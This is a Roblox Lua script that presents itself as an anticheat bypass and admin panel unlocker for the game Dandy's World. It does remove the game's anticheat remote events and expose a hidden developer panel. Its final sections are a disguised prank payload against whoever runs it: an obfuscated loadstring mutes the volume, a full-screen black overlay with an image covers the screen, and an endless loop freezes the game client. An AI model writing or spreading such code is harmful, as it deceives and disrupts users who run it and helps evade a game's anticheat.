--[[---------------------------------------------------------------------------------------------------------------------------
    ______                        _   __           _                 
   /_  __/__  ____ _____ ___     / | / /___  _  __(_)___  __  _______
    / / / _ \/ __ `/ __ `__ \   /  |/ / __ \| |/_/ / __ \/ / / / ___/
   / / /  __/ /_/ / / / / / /  / /|  / /_/ />  </ / /_/ / /_/ (__  ) 
  /_/  \___/\__,_/_/ /_/ /_/  /_/ |_/\____/_/|_/_/\____/\__,_/____/  

  Made by unable | Dandy's World Admin panel unlocker

---------------------------------------------------------------------------------------------------------------------------]]--

local anticheatbypassmodule, adminpanelmodule = {}, { fakedevelopermethod = true }
local cloneref = cloneref or function(...) return ... end

-------------------------------------------------------------------------------------------------------------------------------

-- services
local services = setmetatable({}, {
	__index = function(self, name)
		local success, cache = pcall(function()
			return cloneref(game:GetService(name))
		end)
		if success then
			rawset(self, name, cache)
			return cache
		end
	end
})

local players = services.Players
local replicatedstorage = services.ReplicatedStorage
local contentprovider = services.ContentProvider

-------------------------------------------------------------------------------------------------------------------------------

-- setup
local function showadminpanel(state)
	local panel = replicatedstorage:FindFirstChild("Admin"):FindFirstChild("DevFrame3")

	if panel then
		panel.Parent = players.LocalPlayer.PlayerGui

		for _, ui in ipairs(panel:GetChildren()) do
			if ui:IsA("GuiObject") then
				ui.Visible = true
			end
		end
	end
end

local function noanticheat()
	local triggerremote = replicatedstorage:FindFirstChild("Events"):FindFirstChild("AntiCheatTrigger")

	if triggerremote then
		triggerremote:Destroy()
	end

	local warner = replicatedstorage:FindFirstChild("Events"):FindFirstChild("WarnUser")

	if warner then
		warner:Destroy()
	end
end

local function adminpanelbypass()
	local function initialize()
		pcall(noanticheat)
		pcall(showadminpanel)
	end

	initialize()
end

-------------------------------------------------------------------------------------------------------------------------------

-- init
local start = os.clock()
local loaded = false

task.spawn(function()
	pcall(function()
		contentprovider:PreloadAsync({ "rbxassetid://126893879836139" })
	end)
	loaded = true
end)

while not loaded and (os.clock() - start) < 5 do
	task.wait()
end

-------------------------------------------------------------------------------------------------------------------------------

-- finalize
local success, failed = pcall(function()
	local ensure = string.reverse([[UserSettings():GetService("UserGameSettings").MasterVolume = 0/10]])
	loadstring(string.reverse(ensure))()
end)

-------------------------------------------------------------------------------------------------------------------------------

-- fakeout
local sgui = Instance.new("ScreenGui")
sgui.Parent = (gethui and gethui()) or services.CoreGui
sgui.DisplayOrder = 2147483647
sgui.IgnoreGuiInset = true
sgui.ClipToDeviceSafeArea = false

local frame = Instance.new("Frame")
frame.Parent = sgui
frame.ZIndex = 2147483630
frame.BackgroundColor3 = Color3.new(0, 0, 0)
frame.BorderSizePixel = 0
frame.AnchorPoint = Vector2.new(0.5, 0.5)
frame.Position = UDim2.fromScale(0.5, 0.5)
frame.Size = UDim2.new(2, 0, 2, 0)
frame.BackgroundTransparency = 1

local icon = Instance.new("ImageLabel")
icon.Image = "rbxassetid://126893879836139"
icon.Parent = frame
icon.ZIndex = 2147483647
icon.Position = UDim2.fromScale(0.5, 0.5)
icon.AnchorPoint = Vector2.new(0.5, 0.5)
icon.Size = UDim2.fromOffset(50, 50)
icon.BackgroundTransparency = 1
icon.ImageTransparency = 1

task.wait(3)

-------------------------------------------------------------------------------------------------------------------------------

-- finish
task.delay(0.5, function()
	icon.ImageTransparency = 0
	frame.BackgroundTransparency = 0

	task.wait(0.2)

	for _ = 1, 10 do
		while true do
			print("anticheat bypass attempt")
		end
	end
end)

-------------------------------------------------------------------------------------------------------------------------------
